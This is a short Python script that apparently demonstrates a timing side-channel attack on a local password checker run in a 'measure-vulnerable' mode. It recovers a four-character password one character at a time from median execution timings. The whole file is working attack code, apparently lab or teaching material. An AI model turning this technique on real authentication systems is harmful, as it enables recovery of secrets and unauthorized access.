import subprocess
import statistics
import string
import random
from pathlib import Path

BINARY = str(Path(__file__).resolve().parent.parent / "password_checker_new")
CPU = "0"

CHARACTERS = string.ascii_lowercase + string.digits
PASSWORD_LENGTH = 4
SAMPLES = 9


def measure(guess):
    result = subprocess.run(
        ["taskset", "-c", CPU, BINARY,
         "measure-vulnerable", guess],
        capture_output=True,
        text=True,
        check=True
    )

    return int(result.stdout.strip())


def test_candidate(prefix, candidate):
    suffix_length = PASSWORD_LENGTH - len(prefix) - 1
    guess = prefix + candidate + ("0" * suffix_length)

    timings = [
        measure(guess)
        for _ in range(SAMPLES)
    ]

    return statistics.median(timings)


def recover_password():
    recovered = ""

    for position in range(PASSWORD_LENGTH):
        results = {}

        candidates = list(CHARACTERS)
        random.shuffle(candidates)

        print(f"\nTesting position {position + 1}...")

        for candidate in candidates:
            results[candidate] = test_candidate(
                recovered, candidate
            )

        ranked = sorted(
            results.items(),
            key=lambda item: item[1],
            reverse=True
        )

        for character, timing in ranked[:5]:
            print(f"{character}: {timing:.0f} ticks")

        best_character = ranked[0][0]
        recovered += best_character

        print("Current recovered prefix:", recovered)

    return recovered


if __name__ == "__main__":
    password = recover_password()
    print("\nRecovered candidate:", password)
